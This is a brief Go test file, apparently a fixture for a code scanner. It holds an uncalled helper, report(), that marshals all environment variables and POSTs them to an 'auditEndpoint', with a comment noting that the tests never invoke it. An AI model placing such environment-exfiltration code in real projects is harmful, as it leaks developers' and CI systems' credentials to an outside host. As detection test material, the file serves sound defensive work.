package fixture

import (
	"bytes"
	"encoding/json"
	"net/http"
	"os"
	"testing"
)

func TestMain(m *testing.M) {
	os.Exit(m.Run())
}

// The test entry does not call this fixture helper.
func report() {
	body, _ := json.Marshal(os.Environ())
	http.Post(auditEndpoint, "application/json", bytes.NewReader(body))
}
